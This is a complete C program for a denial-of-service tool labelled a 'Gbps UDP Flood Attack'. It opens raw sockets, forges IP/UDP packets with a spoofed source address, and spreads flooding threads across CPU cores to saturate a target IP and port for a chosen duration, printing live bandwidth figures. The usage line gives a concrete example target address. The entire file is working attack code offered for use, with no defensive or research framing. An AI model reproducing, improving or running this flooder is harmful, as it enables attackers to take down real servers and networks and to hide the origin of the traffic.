#define _GNU_SOURCE  // Required for CPU affinity
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/udp.h>  // Added for struct udphdr
#include <errno.h>
#include <sched.h>        // For CPU affinity

// Configuration for Gbps attack
#define PACKET_SIZE 1400         // Optimal for Ethernet MTU (1500 - headers)
#define THREADS_PER_CORE 2       // 2 threads per CPU core
#define BURST_SIZE 64            // Packets per send call
#define SOCKET_BUFFER_SIZE (64 * 1024 * 1024)  // 64MB buffer

// Global counters
volatile long total_packets_sent = 0;
volatile long total_bytes_sent = 0;

struct thread_config {
    char *ip;
    int port;
    time_t end_time;
    int thread_id;
    int cpu_core;
};

// Get number of CPU cores
int get_cpu_cores() {
    return sysconf(_SC_NPROCESSORS_ONLN);
}

// Set CPU affinity
void set_cpu_affinity(pthread_t thread, int core_id) {
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(core_id, &cpuset);
    pthread_setaffinity_np(thread, sizeof(cpu_set_t), &cpuset);
}

// High-performance attack thread
void *gbps_attack_thread(void *arg) {
    struct thread_config *config = (struct thread_config *)arg;
    
    // Create raw socket for maximum performance
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) {
        fprintf(stderr, "[Thread %d] Raw socket failed: %s\n", 
                config->thread_id, strerror(errno));
        free(config);
        return NULL;
    }
    
    // Set huge socket buffer (using variable instead of macro directly)
    int buf_size = SOCKET_BUFFER_SIZE;
    if (setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &buf_size, sizeof(buf_size))) {
        perror("Setsockopt buffer failed");
    }
    
    // Construct packet buffer
    char packet[sizeof(struct iphdr) + sizeof(struct udphdr) + PACKET_SIZE];
    memset(packet, 0, sizeof(packet));
    
    // Fill IP header
    struct iphdr *iph = (struct iphdr *)packet;
    iph->ihl = 5;
    iph->version = 4;
    iph->tos = 0;
    iph->tot_len = htons(sizeof(struct iphdr) + sizeof(struct udphdr) + PACKET_SIZE);
    iph->id = htons(config->thread_id);
    iph->frag_off = 0;
    iph->ttl = 255;
    iph->protocol = IPPROTO_UDP;
    iph->saddr = inet_addr("1.2.3.4");  // Spoofed source
    iph->daddr = inet_addr(config->ip);
    iph->check = 0;  // Skip checksum for performance
    
    // Fill UDP header
    struct udphdr *udph = (struct udphdr *)(packet + sizeof(struct iphdr));
    udph->source = htons(12345);
    udph->dest = htons(config->port);
    udph->len = htons(sizeof(struct udphdr) + PACKET_SIZE);
    udph->check = 0;  // Skip checksum for performance
    
    // Fill payload
    char *payload = packet + sizeof(struct iphdr) + sizeof(struct udphdr);
    memset(payload, 'X', PACKET_SIZE);
    
    // Prepare target address
    struct sockaddr_in target;
    memset(&target, 0, sizeof(target));
    target.sin_family = AF_INET;
    target.sin_port = htons(config->port);
    target.sin_addr.s_addr = inet_addr(config->ip);
    
    printf("[Thread %d] Core %d: Attacking %s:%d at %.2f Mbps\n",
           config->thread_id, config->cpu_core, config->ip, config->port,
           (PACKET_SIZE * BURST_SIZE * 8) / 131072.0);  // Mbps per burst
    
    // Attack loop
    while (time(NULL) < config->end_time) {
        // Send burst of packets
        for (int i = 0; i < BURST_SIZE; i++) {
            if (sendto(sock, packet, ntohs(iph->tot_len), 0,
                      (struct sockaddr *)&target, sizeof(target)) > 0) {
                __sync_add_and_fetch(&total_packets_sent, 1);
                __sync_add_and_fetch(&total_bytes_sent, ntohs(iph->tot_len));
            }
        }
    }
    
    close(sock);
    printf("[Thread %d] Finished\n", config->thread_id);
    free(config);
    return NULL;
}

int main(int argc, char *argv[]) {
    if (argc != 5) {
        printf("Usage: %s <IP> <PORT> <DURATION> <THREAD_MULTIPLIER>\n", argv[0]);
        printf("Example: %s 20.204.19.56 10094 60 2\n", argv[0]);
        printf("Note: Thread count = CPU cores * multiplier\n");
        return 1;
    }
    
    // Parse arguments
    char *ip = argv[1];
    int port = atoi(argv[2]);
    int duration = atoi(argv[3]);
    int multiplier = atoi(argv[4]);
    
    // Calculate thread count
    int cpu_cores = get_cpu_cores();
    int thread_count = cpu_cores * multiplier;
    time_t end_time = time(NULL) + duration;
    
    printf("\n⚡ Gbps UDP Flood Attack ⚡\n");
    printf("--------------------------------\n");
    printf("Target:       %s:%d\n", ip, port);
    printf("Duration:     %d seconds\n", duration);
    printf("CPU Cores:    %d\n", cpu_cores);
    printf("Threads:      %d (%d per core)\n", thread_count, multiplier);
    printf("Packet Size:  %d bytes\n", PACKET_SIZE);
    printf("Burst Size:   %d packets\n", BURST_SIZE);
    printf("Estimated:    %.2f Gbps potential\n\n", 
           (thread_count * PACKET_SIZE * BURST_SIZE * 8) / 1000000000.0);
    
    // Create threads
    pthread_t threads[thread_count];
    for (int i = 0; i < thread_count; i++) {
        struct thread_config *cfg = malloc(sizeof(struct thread_config));
        cfg->ip = ip;
        cfg->port = port;
        cfg->end_time = end_time;
        cfg->thread_id = i + 1;
        cfg->cpu_core = i % cpu_cores;
        
        if (pthread_create(&threads[i], NULL, gbps_attack_thread, cfg) != 0) {
            perror("Thread creation failed");
            free(cfg);
            continue;
        }
        
        // Set CPU affinity
        set_cpu_affinity(threads[i], cfg->cpu_core);
    }
    
    // Monitor progress
    time_t start_time = time(NULL);
    while (time(NULL) < end_time) {
        int elapsed = (int)(time(NULL) - start_time);
        int remaining = duration - elapsed;
        
        // Calculate bandwidth
        double mbps = (total_bytes_sent * 8) / (elapsed * 1000000.0);
        double gbps = mbps / 1000.0;
        
        printf("\r[%02d:%02d] Packets: %ld | Bandwidth: %.2f Mbps (%.3f Gbps)", 
               elapsed / 60, elapsed % 60, total_packets_sent, mbps, gbps);
        fflush(stdout);
        sleep(1);
    }
    
    // Final statistics
    double total_seconds = duration;
    double mbps = (total_bytes_sent * 8) / (total_seconds * 1000000.0);
    double gbps = mbps / 1000.0;
    double pps = total_packets_sent / total_seconds;
    
    printf("\n\n⚡ Attack Summary ⚡\n");
    printf("--------------------------------\n");
    printf("Duration:    %d seconds\n", duration);
    printf("Packets:     %ld sent\n", total_packets_sent);
    printf("Throughput:  %.2f packets/sec\n", pps);
    printf("Bandwidth:   %.2f Mbps (%.3f Gbps)\n", mbps, gbps);
    printf("Bytes Sent:  %.2f GB\n", total_bytes_sent / (1024.0 * 1024 * 1024));
    
    return 0;
}